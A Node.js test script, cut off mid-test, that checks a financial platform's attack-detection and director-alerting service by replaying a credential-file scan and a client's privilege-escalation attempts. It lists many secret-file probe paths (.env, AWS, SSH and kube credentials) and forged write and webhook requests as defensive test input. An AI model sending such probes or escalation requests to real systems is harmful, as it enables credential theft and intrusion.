#!/usr/bin/env node
/* An attempted hack is noticed, and the directors are told.
 *
 * WHAT HAPPENED. On 13 December 2026 a signed-in client spent two hours
 * asking production for things no client's screen asks for —
 * /api/admin/withdrawals, /api/users, the employees table, rows written
 * straight into the transactions table. The server answered 403 well over a
 * hundred times. Nobody knew until a director noticed the account a day
 * later. On 15 December a scanner asked for 1,143 secret files in five
 * seconds; nobody would have known about that either.
 *
 * WHAT THIS HOLDS, against the real observer, the real table API, the real
 * role guards, the real Paystack webhook and a real database:
 *
 *  - ordinary use raises nothing: a client reading their own rows, a
 *    mistyped address, a wrong password, a FICA refusal, and — above all — a
 *    STAFF member refused a tool, however often;
 *  - the scan of 15 December, replayed, is ONE email to
 *    directors@svcapital.co.za, sent after the burst has finished, that says
 *    how many, from where, and that all of it was refused;
 *  - a thousand requests are a couple of rows, not a thousand;
 *  - the attack of 13 December, replayed, is an email marked as aimed at the
 *    platform that names the account — and a single forbidden write is
 *    enough on its own;
 *  - a forged payment notification is reported; a genuine one is not;
 *  - sign-in refused again and again, and attack strings in an address;
 *  - the inbox is not flooded: one email for everything due, spaced, with
 *    later evidence folded into the next one, and a second instance sending
 *    nothing;
 *  - a send that fails is tried again; a send that is switched off is not
 *    retried every minute;
 *  - nothing an attacker types reaches the email as markup or into the
 *    subject line;
 *  - noticing never breaks the request it is noticing;
 *  - it is wired in: the observer first, the sweep scheduled, the tables
 *    created, staff told.
 *
 * Run: DATABASE_URL=… node server/scripts/check-attack-alerts.cjs
 */
'use strict';

const path   = require('path');
const fs     = require('fs');
const os     = require('os');
const net    = require('net');
const crypto = require('crypto');

const ROOT = path.join(__dirname, '..', '..');
const read = f => fs.readFileSync(path.join(ROOT, f), 'utf8');

let pass = 0, fail = 0;
const ok = (name, cond, detail) => {
  if (cond) { pass++; console.log(`  ✓ ${name}`); }
  else { fail++; console.log(`  ✗ ${name}${detail ? `\n      ${detail}` : ''}`); }
};

if (!process.env.DATABASE_URL) {
  console.log('  SKIP  DATABASE_URL not set — this check needs a scratch Postgres');
  process.exit(0);
}
process.env.JWT_SECRET          = process.env.JWT_SECRET || 'check-only-not-a-real-secret';
process.env.RESEND_API_KEY      = 'check-only-not-a-real-key';
process.env.PAYSTACK_SECRET_KEY = 'sk_check_only_not_a_real_key';
delete process.env.SESSION_BINDING;
delete process.env.SECURITY_ALERT_EMAIL;
delete process.env.RAILWAY_ENVIRONMENT_NAME;

/* Every email the platform really tries to send. */
const outbox = [];
global.fetch = async (url, opts) => {
  if (!/api\.resend\.com/.test(String(url))) throw new Error('this check sends nothing anywhere else: ' + url);
  const m = JSON.parse(opts.body);
  outbox.push({ to: m.to[0], subject: m.subject, html: m.html, text: m.text });
  return { ok: true, status: 200, json: async () => ({ id: 're_check_' + outbox.length }) };
};

const DIRECTORS = 'directors@svcapital.co.za';

(async () => {
  const db = require(path.join(ROOT, 'server/db/pool'));
  const quiet = { log: console.log, warn: console.warn, error: console.error };
  const hush = () => { console.log = (...a) => { if (/^\s*(✓|✗)|passed|^\n/.test(String(a[0]))) quiet.log(...a); }; console.warn = () => {}; console.error = () => {}; };
  const loud = () => Object.assign(console, quiet);
  let srv;
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'svc-attack-'));
  try {
    const jwt      = require(path.join(ROOT, 'server/node_modules/jsonwebtoken'));
    const express  = require(path.join(ROOT, 'server/node_modules/express'));
    const cookieParser = require(path.join(ROOT, 'server/node_modules/cookie-parser'));
    const alerts   = require(path.join(ROOT, 'server/services/attackAlerts'));
    const { requireAuth, requireRole } = require(path.join(ROOT, 'server/middleware/auth'));
    const staffOnly = require(path.join(ROOT, 'server/middleware/staffOnly'));
    const guard    = require(path.join(ROOT, 'server/middleware/notTheWebsite'));
    const unknown  = require(path.join(ROOT, 'server/middleware/unknownAddress'));

    await db.query('DELETE FROM attack_attempts');
    await db.query('DELETE FROM attack_alerts');
    await db.query(`DELETE FROM email_logs WHERE type = 'security_alert'`);
    /* A real staff member: a staff session is checked against the record. */
    await db.query(`DELETE FROM employees WHERE id = 'EMP-AA-STF'`);
    await db.query(
      `INSERT INTO employees (id, first_name, last_name, email, role, level, status, pin_set, app_access)
       VALUES ('EMP-AA-STF','Check','Staff','emp-aa-stf@svcapital.co.za','Analyst','junior','active',true,$1::TEXT[])`,
      [['employee']]);

    fs.writeFileSync(path.join(dir, 'index.html'), '<h1>home</h1>');
    fs.writeFileSync(path.join(dir, 'login.html'), '<h1>login</h1>');
    /* A real page with a name scanners also ask every site for. */
    fs.writeFileSync(path.join(dir, 'console.html'), '<h1>console</h1>');

    const sign = p => jwt.sign(p, process.env.JWT_SECRET, { expiresIn: '1h' });
    const T = {
      atk:    sign({ id: 'aa-u-atk', role: 'investor', email: 'aa-atk@aa.example.test', investorId: 'AA-ATK' }),
      client: sign({ id: 'aa-u-cli', role: 'investor', email: 'aa-client@aa.example.test', investorId: 'AA-CLI' }),
      stuck:  sign({ id: 'aa-u-stk', role: 'investor', email: 'aa-stuck@aa.example.test', investorId: 'AA-STK' }),
      staff:  sign({ id: 'EMP-AA-STF', empId: 'EMP-AA-STF', role: 'staff', email: 'emp-aa-stf@svcapital.co.za' }),
      ifa:    sign({ id: 'aa-u-ifa', role: 'ifa', email: 'aa-ifa@aa.example.test', ifaId: 'AA-IFA' }),
    };

    /* The server, in the order server/index.js builds it: the observer
       first, then the real pieces. */
    const app = express();
    app.set('trust proxy', true);
    app.use(alerts.observe);
    app.use(express.json({ limit: '1mb', verify: (req, _res, buf) => { req.rawBody = buf; } }));
    app.use(cookieParser());
    app.use('/api/tables', require(path.join(ROOT, 'server/routes/tables.js')));
    app.use('/api/payments', require(path.join(ROOT, 'server/routes/payments.js')));
    app.get('/api/admin/withdrawals', requireAuth, requireRole('admin', 'director'), (_q, s) => s.json({ ok: true }));
    app.get('/api/admin/eft-approve', requireAuth, requireRole('admin', 'director'), (_q, s) => s.json({ ok: true }));
    app.get('/api/reports/clients', requireAuth, staffOnly.requireConsole, (_q, s) => s.json({ ok: true }));
    app.get('/api/staff/tool', requireAuth, staffOnly.requireStaff, (_q, s) => s.json({ ok: true }));
    app.get('/api/users', requireAuth, (q, s) => (['admin', 'director'].includes(q.user.role)
      ? s.json([]) : s.status(403).json({ error: 'Forbidden.' })));
    /* An ordinary business refusal: the bank account is not verified yet. */
    app.post('/api/withdrawals/request', requireAuth, (_q, s) => s.status(403).json({ error: 'Verify your bank account first.', code: 'bank_not_verified' }));
    /* Sign-in, as routes/auth.js answers: 401 for a wrong password, 429 once locked. */
    app.post('/api/auth/login', (q, s) => (q.body.locked ? s.status(429).json({ error: 'Account locked' })
      : q.body.password === 'right' ? s.json({ token: 'x' }) : s.status(401).json({ error: 'Incorrect email or password.' })));
    app.post('/api/auth/staff-token', (q, s) => (q.body.locked ? s.status(429).json({ error: 'Account locked' }) : s.status(401).json({ error: 'no' })));
    app.use(guard.notTheWebsite);
    app.use(unknown.hiddenPaths);
    app.use(express.static(dir, { index: 'index.html' }));
    app.get('*', unknown.pageOrNotFound(dir));
    app.use((err, _q, s, _n) => s.status(err.status || 500).json({ error: 'error' }));
    srv = await new Promise(r => { const x = app.listen(0, '127.0.0.1', () => r(x)); });

    /* A raw socket: the path goes out exactly as written, and the address
       the request "came from" is whatever the proxy header says. */
    const raw = (method, p, { ip = '198.51.100.1', token, body, ua = 'Mozilla/5.0 (check)', headers = {} } = {}) => new Promise(resolve => {
      const data = body === undefined ? null : Buffer.from(typeof body === 'string' ? body : JSON.stringify(body));
      const lines = [`${method} ${p} HTTP/1.1`, 'Host: platform.svcapital.co.za', 'Connection: close',
        `X-Forwarded-For: ${ip}`, `User-Agent: ${ua}`];
      if (token) lines.push(`Authorization: Bearer ${token}`);
      if (data) lines.push('Content-Type: application/json', `Content-Length: ${data.length}`);
      for (const [k, v] of Object.entries(headers)) lines.push(`${k}: ${v}`);
      const sock = net.connect(srv.address().port, '127.0.0.1', () => {
        sock.write(lines.join('\r\n') + '\r\n\r\n'); if (data) sock.write(data);
      });
      let buf = '';
      sock.on('data', c => buf += c);
      sock.on('end', () => resolve({ status: Number((buf.match(/^HTTP\/1\.1 (\d+)/) || [])[1]), body: buf.split('\r\n\r\n').slice(1).join('\r\n\r\n') }));
      sock.on('error', e => resolve({ status: 0, body: String(e.message) }));
    });
    const settle = async () => { await new Promise(r => setTimeout(r, 30)); await alerts.flush(); };
    const rowsFor = async ip => (await db.query('SELECT * FROM attack_attempts WHERE source = $1 ORDER BY kind, first_seen', [ip])).rows;
    const hitsOf = (rows, kind) => rows.filter(r => r.kind === kind).reduce((a, r) => a + r.hits, 0);
    /* Sends that the sweep makes, captured. */
    const sent = [];
    const capture = async (to, mail) => { sent.push({ to, ...mail }); return true; };
    /* A CLOCK THIS CHECK HOLDS. "One summary a day, at seven" cannot be
       tested against whatever time the suite happens to run, so every attempt
       is stamped with this clock and every sweep is told what time it is.
       Minute 0 is 06:00 on Monday 21 December 2026, South African time —
       an hour BEFORE the summary. So: 07:00 that day is minute 60, midnight
       is minute 1080, 07:00 the next day is minute 1500, the day after 2940. */
    const BASE = Date.UTC(2026, 11, 21, 4, 0);
    let CLOCK = BASE;
    alerts._setClock(() => new Date(CLOCK));
    const at = mins => new Date(BASE + mins * 60000);
    const setTime = mins => { CLOCK = BASE + mins * 60000; };
    const T0 = BASE;

    hush();

    /* ─────────────────────────────────────────────────────────────── */
    console.log('\nordinary use raises nothing');
    {
      const IP = '203.0.113.10';
      const a = await raw('GET', '/', { ip: IP });
      const b = await raw('GET', '/login', { ip: IP });
      const c = await raw('GET', '/groupz', { ip: IP });                 // mistyped
      const d = await raw('GET', '/favicon.ico', { ip: IP });            // every browser asks
      const e = await raw('GET', '/js/portal.js.map', { ip: IP });       // developer tools ask
      const f = await raw('POST', '/api/auth/login', { ip: IP, body: { email: 'aa-client@aa.example.test', password: 'wrong' } });
      const g = await raw('GET', '/api/tables/investment_pools', { ip: IP, token: T.client });
      const h = await raw('GET', '/api/admin/withdrawals', { ip: IP });  // no session at all
      ok('the requests really were made', a.status === 200 && b.status === 200 && c.status === 404 && d.status === 404
        && e.status === 404 && f.status === 401 && g.status === 200 && h.status === 401,
        [a, b, c, d, e, f, g, h].map(x => x.status).join(' '));
      const pg = await raw('GET', '/console', { ip: IP });
      ok('a real page is served even if its name is one scanners ask for', pg.status === 200 && /console/.test(pg.body), `HTTP ${pg.status}`);
      await settle();
      ok('a page, a mistyped address, a missing icon, a wrong password and a client reading the catalogue leave no trace',
         (await rowsFor(IP)).length === 0, JSON.stringify((await rowsFor(IP)).map(r => r.kind)));
    }
    {
      /* THE ONE THAT MATTERS MOST. A staff member without a tool is refused
         it every day. Counting that would put colleagues' names in an email
         headed "attempted hack". */
      const IP = '203.0.113.11';
      for (let i = 0; i < 30; i++) {
        await raw('GET', '/api/admin/withdrawals', { ip: IP, token: T.staff });
        await raw('GET', '/api/reports/clients', { ip: IP, token: T.staff });
      }
      const r = await raw('GET', '/api/admin/withdrawals', { ip: IP, token: T.staff });
      ok('a staff member IS refused the tool', r.status === 403, `HTTP ${r.status}`);
      await raw('PUT', '/api/tables/employees/EMP-AA-OTHER', { ip: IP, token: T.staff, body: { role: 'Director' } });
      await settle();
      ok('and sixty refusals of a staff member are not counted at all', (await rowsFor(IP)).length === 0,
         JSON.stringify((await rowsFor(IP)).map(r => `${r.kind}×${r.hits}`)));
      const IP2 = '203.0.113.12';
      for (let i = 0; i < 12; i++) await raw('GET', '/api/admin/withdrawals', { ip: IP2, token: T.ifa });
      await settle();
      ok('nor of an adviser', (await rowsFor(IP2)).length === 0);
    }
    {
      const IP = '203.0.113.13';
      const r = await raw('POST', '/api/withdrawals/request', { ip: IP, token: T.stuck, body: { amount: 100 } });
      ok('a client whose bank account is not verified is refused', r.status === 403, `HTTP ${r.status}`);
      await settle();
      const rows = await rowsFor(IP);
      ok('that is counted — as an ordinary refusal, one point', rows.length === 1 && rows[0].kind === 'refused' && rows[0].hits === 1
        && alerts.KINDS.refused.weight === 1, JSON.stringify(rows.map(r => r.kind)));
      const out = await alerts.sweep({ now: at(5), send: capture });
      ok('and nobody is emailed about any of the above', out.sent === false && sent.length === 0, JSON.stringify(out));
    }

    /* ─────────────────────────────────────────────────────────────── */
    console.log('\nthe scan of 15 December, replayed');
    const SCAN_IP = '35.234.113.197';
    const SCANNED = ['/2023/.env', '/.env', '/.env/.env', '/.aws/credentials', '/.aws/config', '/.ssh/id_rsa', '/.ssh/id_ed25519',
      '/.ssh/authorized_keys', '/.kube/config', '/.npmrc', '/.pypirc', '/.netrc', '/.pgpass', '/.htpasswd', '/.bash_history',
      '/.DS_Store', '/.secrets', '/.credentials', '/.dockercfg', '/.s3cfg', '/.azure/credentials', '/.git/config',
      '/aws_credentials', '/aws-credentials', '/credentials', '/secrets', '/config', '/configs', '/backup', '/backups',
      '/wp-config', '/phpinfo', '/env', '/actuator/env', '/actuator/heapdump', '/configprops', '/server-status',
      '/_profiler/phpinfo', '/_netrc', '/Procfile', '/error_log', '/id_rsa', '/authorized_keys', '/core', '/parseable-env-secret',
      '/server/package.json', '/server/index.js', '/node_modules/x/package.json', '/_data/x.csv', '/wp-login.php',
      '/wp-content/plugins/', '/xmlrpc.php', '/backup.sql', '/db.zip', '/config.yml', '/admin.php'];
    {
      let refused = 0;
      for (const p of SCANNED) { const r = await raw('GET', p, { ip: SCAN_IP, ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36' }); if (r.status === 404) refused++; }
      ok(`all ${SCANNED.length} were answered 404`, refused === SCANNED.length, `${refused}`);
      await settle();
      const rows = await rowsFor(SCAN_IP);
      ok('every one of them was counted as a probe', hitsOf(rows, 'probe') === SCANNED.length && rows.every(r => r.kind === 'probe'),
         JSON.stringify(rows.map(r => `${r.kind}×${r.hits}`)));
      ok('in a row or two, not one per request', rows.length <= 2, `${rows.length} rows`);
      ok('with a few examples kept, not all of them', rows[0].samples.length >= 3 && rows[0].samples.length <= 12
        && rows[0].samples.every(s => /^GET \//.test(s)), JSON.stringify(rows[0].samples));
      ok('and the software it said it was', /Windows NT 10\.0/.test(rows[0].user_agent || ''));

      const early = await alerts.sweep({ now: at(0.5), send: capture });
      ok('nobody is emailed while the burst may still be going', early.sent === false && sent.length === 0, JSON.stringify(early));
      /* It is ten past six. A scan is not news that cannot wait: in its first
         six days this sent sixteen emails, all about scans, six on one day. */
      const held = await alerts.sweep({ now: at(10), send: capture });
      ok('A SCAN NO LONGER EMAILS AT ONCE — it is held for the morning', held.sent === false && held.reason === 'held for the daily summary'
        && held.waiting === 1 && sent.length === 0, JSON.stringify(held));
      const stillHeld = await alerts.sweep({ now: at(59), send: capture });
      ok('still held at a minute to seven', stillHeld.sent === false && sent.length === 0, JSON.stringify(stillHeld));
      const out = await alerts.sweep({ now: at(61), send: capture });
      ok('at seven, one email goes', out.sent === true && out.daily === true && sent.length === 1 && alerts.DAILY_HOUR === 7, JSON.stringify(out));
      ok('seven South African time, which is five by the server\'s clock',
         alerts.summaryHourHasCome(new Date(Date.UTC(2026, 11, 21, 4, 59))) === false
         && alerts.summaryHourHasCome(new Date(Date.UTC(2026, 11, 21, 5, 0))) === true
         && alerts.summaryHourHasCome(new Date(Date.UTC(2026, 11, 21, 13, 0))) === true
         && alerts.summaryHourHasCome(new Date(Date.UTC(2026, 11, 21, 22, 30))) === false);
      const m = sent[0] || { subject: '', text: '', html: '' };
      ok('to directors@svcapital.co.za', m.to === DIRECTORS && alerts.recipient() === DIRECTORS && alerts.DEFAULT_RECIPIENT === DIRECTORS, m.to);
      ok('headed as an attempted hack, and as the daily summary', /^Attempted hack detected — daily summary: an automated scan was refused$/.test(m.subject), m.subject);
      ok('it says where from', m.text.includes(SCAN_IP) && m.html.includes(SCAN_IP));
      ok('and how many', m.text.includes(`${SCANNED.length} times`), m.text.slice(0, 600));
      ok('and what was being looked for', /Looked for secret files, backups or the platform’s source code/.test(m.text));
      ok('with examples', /for example: GET \//.test(m.text));
      ok('and when, in South African time', /\(South African time\)/.test(m.text) && /\d{1,2} \w{3,4}\.? \d{4}/.test(m.text), m.text.slice(0, 400));
      ok('it says, in so many words, that everything was refused', /Every request described here was REFUSED/.test(m.text)
        && /not that they got in, and not that anything was read, changed or taken/.test(m.text));
      ok('and that a scan needs no action', /What to do: No action is needed/.test(m.text));
      ok('it does not call a scan an attack aimed at us', !/AIMED AT THE PLATFORM/.test(m.text) && out.serious === false);
      ok('it names the site and says what it is', /This is the daily summary for platform\.svcapital\.co\.za/.test(m.text), m.text.slice(0, 160));
      ok('and says why the reader is getting it', m.text.includes(`sent to ${DIRECTORS}`));
      ok('and how the two kinds of message differ', /Anything aimed at the platform is sent within minutes/.test(m.text)
        && /held for one summary a day, at 07:00 South African time; a day with none sends nothing/.test(m.text));
      const rows2 = await rowsFor(SCAN_IP);
      ok('what was reported is marked reported', rows2.every(r => r.alert_id === out.id), JSON.stringify(rows2.map(r => r.alert_id)));
      const again = await alerts.sweep({ now: at(62), send: capture });
      ok('and is not reported twice', again.sent === false && sent.length === 1, JSON.stringify(again));
      const { rows: log } = await db.query('SELECT * FROM attack_alerts');
      ok('the email is on record, as a summary', log.length === 1 && log[0].recipient === DIRECTORS && log[0].delivered === true
        && log[0].serious === false && log[0].daily === true && log[0].sources === 1 && log[0].score === SCANNED.length && /REFUSED/.test(log[0].body),
         JSON.stringify(log.map(l => [l.recipient, l.delivered, l.sources, l.score])));
    }

    console.log('\na thousand requests are not a thousand rows');
    setTime(100);                                   // 07:40, after the day's summary has gone
    {
      const IP = '198.51.100.77';
      const before = (await db.query('SELECT COUNT(*)::int AS n FROM attack_attempts')).rows[0].n;
      const batch = [];
      for (let i = 0; i < 1143; i++) batch.push(raw('GET', `/${2000 + (i % 30)}/.env`, { ip: IP }));
      const res = await Promise.all(batch);
      ok('1,143 requests, all refused', res.every(r => r.status === 404), String(res.filter(r => r.status !== 404).length));
      await settle(); await settle();
      const rows = await rowsFor(IP);
      const after = (await db.query('SELECT COUNT(*)::int AS n FROM attack_attempts')).rows[0].n;
      ok('all 1,143 counted', hitsOf(rows, 'probe') === 1143, String(hitsOf(rows, 'probe')));
      ok('in at most a handful of rows', after - before <= 4, `${after - before} rows`);
    }

    console.log('\na stray request is not a scan');
    {
      const IP = '198.51.100.5';
      await raw('GET', '/.env', { ip: IP });
      await raw('GET', '/wp-login.php', { ip: IP });
      await settle();
      ok('two probes from one address are counted', hitsOf(await rowsFor(IP), 'probe') === 2);
      const due = alerts.dueSources(await rowsFor(IP), at(400));
      ok('and are not worth an email, then or later', due.length === 0 && alerts.THRESHOLD === 10);
    }

    console.log('\nbackground scanning does not fill the inbox: one summary a day');
    {
      /* The thousand-request source above is due, and today's summary went
         at a minute past seven. */
      const soon = await alerts.sweep({ now: at(200), send: capture });
      ok('a second scan the same morning is held — today has had its summary', soon.sent === false && soon.reason === 'held for the daily summary'
        && sent.length === 1, JSON.stringify(soon));
      const evening = await alerts.sweep({ now: at(1079), send: capture });
      ok('still held at a minute to midnight', evening.sent === false && sent.length === 1, JSON.stringify(evening));
      const smallHours = await alerts.sweep({ now: at(1090), send: capture });
      ok('and after midnight: a new day, but not yet seven', smallHours.sent === false && sent.length === 1, JSON.stringify(smallHours));
      const before7 = await alerts.sweep({ now: at(1499), send: capture });
      ok('and at a minute to seven the next morning', before7.sent === false && sent.length === 1, JSON.stringify(before7));
      const later = await alerts.sweep({ now: at(1501), send: capture });
      ok('it goes in the next morning\'s summary', later.sent === true && later.daily === true && sent.length === 2, JSON.stringify(later));
      ok('saying 1 143', /1[\s\u00a0,]?143 times/.test(sent[1].text), sent[1].text.slice(0, 500));
      ok('and headed as the summary', /^Attempted hack detected — daily summary: /.test(sent[1].subject), sent[1].subject);
    }

    /* ─────────────────────────────────────────────────────────────── */
    console.log('\nthe attack of 13 December, replayed');
    setTime(1510);                                  // ten past seven: the day's summary went nine minutes ago
    const ATK_IP = '64.227.104.165';
    {
      const r1 = await raw('GET', '/api/admin/withdrawals', { ip: ATK_IP, token: T.atk });
      const r2 = await raw('GET', '/api/admin/eft-approve', { ip: ATK_IP, token: T.atk });
      const r3 = await raw('GET', '/api/users', { ip: ATK_IP, token: T.atk });
      const r4 = await raw('GET', '/api/tables/employees', { ip: ATK_IP, token: T.atk });
      const r5 = await raw('GET', '/api/tables/audit_events', { ip: ATK_IP, token: T.atk });
      const r6 = await raw('PUT', '/api/tables/investors/AA-ATK', { ip: ATK_IP, token: T.atk, body: { fica_status: 'approved', wallet_balance: 50000 } });
      const r7 = await raw('POST', '/api/tables/employees', { ip: ATK_IP, token: T.atk, body: { role: 'Director' } });
      const r8 = await raw('GET', '/api/reports/clients', { ip: ATK_IP, token: T.atk });
      const r9 = await raw('GET', '/api/staff/tool', { ip: ATK_IP, token: T.atk });
      ok('every one of the attacker\'s requests is refused, as it was', [r1, r2, r3, r4, r5, r6, r7, r8, r9].every(r => r.status === 403),
         [r1, r2, r3, r4, r5, r6, r7, r8, r9].map(r => r.status).join(' '));
      await settle();
      const rows = await rowsFor(ATK_IP);
      ok('reaching for staff functions is counted as that', hitsOf(rows, 'staff_area') === 4, JSON.stringify(rows.map(r => `${r.kind}×${r.hits}`)));
      ok('reading tables a client cannot read, as that', hitsOf(rows, 'forbidden_read') === 2);
      ok('writing what a client cannot write, as that', hitsOf(rows, 'forbidden_write') === 2);
      ok('a staff-only list outside /api/admin/ is at least an ordinary refusal', hitsOf(rows, 'refused') === 1);
      ok('each against the account that did it', rows.every(r => r.account === 'aa-atk@aa.example.test'), JSON.stringify(rows.map(r => r.account)));

      /* Today's summary has already gone. This is a different matter and
         does not wait for tomorrow's. */
      const out = await alerts.sweep({ now: at(1512), send: capture });
      ok('THE DIRECTORS ARE EMAILED AT ONCE — two minutes on, not at seven tomorrow', out.sent === true && out.serious === true
        && out.daily === false && sent.length === 3, JSON.stringify(out));
      const m = sent[2] || { subject: '', text: '', html: '' };
      ok('and it is not headed as a summary', !/daily summary/.test(m.subject) && !/This is the daily summary/.test(m.text), m.subject);
      ok('the subject says a client did it', /^Attempted hack detected — a signed-in client tried to reach what clients cannot$/.test(m.subject), m.subject);
      ok('it is marked as aimed at the platform', /AIMED AT THE PLATFORM/.test(m.text) && /aimed at the platform/.test(m.html));
      ok('it names the account', /Signed in as aa-atk@aa\.example\.test/.test(m.text));
      ok('and the address', m.text.includes(ATK_IP));
      ok('it lists what was tried', /Tried to change records a client cannot change — 2 times/.test(m.text)
        && /Called functions only staff may use, while signed in as a client — 4 times/.test(m.text)
        && /Tried to read records a client cannot read — 2 times/.test(m.text), m.text);
      ok('with the requests themselves', /PUT \/api\/tables\/investors\/AA-ATK/.test(m.text) && /GET \/api\/admin\/withdrawals/.test(m.text));
      ok('and what to do: find the client, and approve nothing first', /Clients, then search for aa-atk@aa\.example\.test/.test(m.text)
        && /do not approve a withdrawal, a deposit or a bank-account change for this client first/.test(m.text));
      ok('it still says everything was refused', /Every request described here was REFUSED/.test(m.text));
      ok('the account name is in the body and NOT in the subject', !/aa-atk/.test(m.subject) && !m.subject.includes(ATK_IP));
    }
    {
      /* One forbidden write is the whole threshold. The ordinary portal and
         app never send one — a month of production shows none. */
      const IP = '64.227.104.166';
      setTime(1513);
      const r = await raw('DELETE', '/api/tables/transactions/SOME-TX', { ip: IP, token: T.atk });
      ok('a client deleting a transaction is refused', r.status === 403, `HTTP ${r.status}`);
      await settle();
      const due = alerts.dueSources(await rowsFor(IP), at(1516));
      ok('and that one request is enough to be reported', due.length === 1 && due[0].serious === true && due[0].score >= alerts.THRESHOLD
        && alerts.KINDS.forbidden_write.weight >= alerts.THRESHOLD, JSON.stringify(due.map(d => d.score)));
      const soon = await alerts.sweep({ now: at(1517), send: capture });
      ok('five minutes after the last one, it waits', soon.sent === false && soon.reason === 'spaced' && sent.length === 3, JSON.stringify(soon));
      const out = await alerts.sweep({ now: at(1528), send: capture });
      ok('and goes at fifteen', out.sent === true && out.daily === false && sent.length === 4 && alerts.SERIOUS_SPACING_MIN === 15, JSON.stringify(out));
    }
    {
      const IP = '203.0.113.50';
      setTime(1530);
      for (let i = 0; i < 9; i++) await raw('POST', '/api/withdrawals/request', { ip: IP, token: T.stuck, body: { amount: 100 } });
      await settle();
      ok('a stuck client refused nine times is not reported', alerts.dueSources(await rowsFor(IP), at(1540)).length === 0);
      await raw('POST', '/api/withdrawals/request', { ip: IP, token: T.stuck, body: { amount: 100 } });
      await settle();
      const due = alerts.dueSources(await rowsFor(IP), at(1540));
      ok('at ten, it is — and not as an attack, and not as something that cannot wait', due.length === 1 && due[0].serious === false
        && due[0].urgent === false, JSON.stringify(due.map(d => [d.score, d.serious, d.urgent])));
      const mail = alerts.compose(due, { daily: true });
      ok('the summary says a client was refused unusually often', /daily summary: a client was refused an unusual number of times$/.test(mail.subject), mail.subject);
      ok('and suggests they may simply be stuck', /it may simply be a client who is stuck and needs a call/.test(mail.text));
      ok('without the words "aimed at"', !/AIMED AT/.test(mail.text));
    }
    {
      /* FICA not finished is ordinary too, even though it is on the table API. */
      const res = { statusCode: 403, locals: {} };
      alerts.ordinary(res);
      const c = alerts.classify({ method: 'POST', originalUrl: '/api/tables/transactions', user: { role: 'investor', email: 'x@aa.example.test' } }, res);
      ok('a refusal a route calls ordinary is one point, wherever it is', c && c.kind === 'refused', JSON.stringify(c));
      const TABLES = read('server/routes/tables.js');
      ok('and the table API calls its FICA refusal ordinary', /attackAlerts'\)\.ordinary\(res\);\s*return res\.status\(403\)\.json\(\{ error: _ficaRefusal \}\)/.test(TABLES));
    }

    /* ─────────────────────────────────────────────────────────────── */
    {
      const only = kind => alerts.compose(alerts.dueSources([{ id: 'k', source: '10.8.8.8', kind, account: 'aa-atk@aa.example.test', hits: 3, first_seen: at(0), last_seen: at(0), samples: [], user_agent: '', host: '' }], at(5)));
      ok('a client who only reached for staff functions gets the same advice', /Clients, then search for aa-atk@aa\.example\.test/.test(only('staff_area').text) && /AIMED AT THE PLATFORM/.test(only('staff_area').text));
      ok('and so does one who only tried to read', /Clients, then search for aa-atk@aa\.example\.test/.test(only('forbidden_read').text));
      /* 22:30 UTC on the 13th is half past midnight on the 14th in Johannesburg. */
      const late = new Date(Date.UTC(2026, 11, 13, 22, 30));
      const tz = alerts.compose(alerts.dueSources([{ id: 't', source: '10.8.8.9', kind: 'probe', account: '', hits: 10, first_seen: late, last_seen: late, samples: [], user_agent: '', host: '' }], new Date(late.getTime() + 120000)));
      ok('times are South African, not the server\'s', /At 14 Dec\.? 2026,? 00:30 \(South African time\)/.test(tz.text), tz.text.slice(0, 400));
    }

    console.log('\na payment notification Paystack did not sign');
    setTime(1540);
    {
      const IP = '45.155.205.9';
      const payload = { event: 'charge.success', data: { reference: 'SVC-FORGED', amount: 5000000, metadata: { investor_id: 'AA-ATK' } } };
      const r = await raw('POST', '/api/payments/paystack/webhook', { ip: IP, body: payload, headers: { 'x-paystack-signature': 'deadbeef' } });
      ok('is refused', r.status === 400, `HTTP ${r.status} ${r.body.slice(0, 80)}`);
      const body = JSON.stringify({ event: 'check.ping', data: {} });
      const good = crypto.createHmac('sha512', process.env.PAYSTACK_SECRET_KEY).update(body).digest('hex');
      const g = await raw('POST', '/api/payments/paystack/webhook', { ip: '52.31.139.75', body, headers: { 'x-paystack-signature': good } });
      ok('a genuine one is accepted', g.status === 200, `HTTP ${g.status}`);
      await settle();
      const rows = await rowsFor(IP);
      ok('the forgery is counted', rows.length === 1 && rows[0].kind === 'forged_webhook', JSON.stringify(rows.map(x => x.kind)));
      ok('the genuine one is not', (await rowsFor('52.31.139.75')).length === 0);
      const due = alerts.dueSources(rows, at(1545));
      ok('one forgery is enough to be reported, and at once', due.length === 1 && due[0].serious === true && due[0].urgent === true);
      const mail = alerts.compose(due);
      ok('the email says what it was', /a forged payment notification was refused$/.test(mail.subject)
        && /Sent a payment notification that Paystack did not sign — 1 time\b/.test(mail.text), mail.subject);
      ok('and that nothing was credited', /What to do: Nothing was credited\./.test(mail.text));
      ok('routes/payments.js flags it at the refusal', /flag\(res, 'forged_webhook'\);\s*return res\.status\(400\)\.json\(\{ error: 'Invalid signature' \}\)/.test(read('server/routes/payments.js')));
      ok('routes/fica.js counts an unsigned identity result', /Invalid signature — ignored\.'\);\s*require\('\.\.\/services\/attackAlerts'\)\.note\(\{ kind: 'forged_callback'/.test(read('server/routes/fica.js')));
    }

    console.log('\nsign-in refused again and again');
    {
      const IP = '185.220.101.4';
      for (let i = 0; i < 9; i++) await raw('POST', '/api/auth/login', { ip: IP, body: { email: `aa-victim${i % 3}@aa.example.test`, password: 'x', locked: true } });
      await settle();
      ok('nine refusals are counted', hitsOf(await rowsFor(IP), 'client_signin') === 9);
      ok('and are not yet worth an email', alerts.dueSources(await rowsFor(IP), at(1550)).length === 0);
      await raw('POST', '/api/auth/login', { ip: IP, body: { email: 'aa-victim0@aa.example.test', password: 'x', locked: true } });
      await settle();
      const due = alerts.dueSources(await rowsFor(IP), at(1550));
      ok('ten are — for the summary: the accounts lock themselves, and nobody has got in', due.length === 1 && due[0].serious === false && due[0].urgent === false);
      const mail = alerts.compose(due, { daily: true });
      ok('the email lists the accounts that were tried', /Accounts tried: /.test(mail.text) && ['0', '1', '2'].every(n => mail.text.includes(`aa-victim${n}@aa.example.test`)), mail.text.slice(0, 500));
      ok('and calls it what it is', /repeated sign-in attempts were refused$/.test(mail.subject) && /password\s+guessing/.test(mail.text), mail.subject);

      const IP2 = '185.220.101.5';
      for (let i = 0; i < 4; i++) await raw('POST', '/api/auth/staff-token', { ip: IP2, body: { email: 'emp-aa-dir@svcapital.co.za', locked: true } });
      await settle();
      const due2 = alerts.dueSources(await rowsFor(IP2), at(1550));
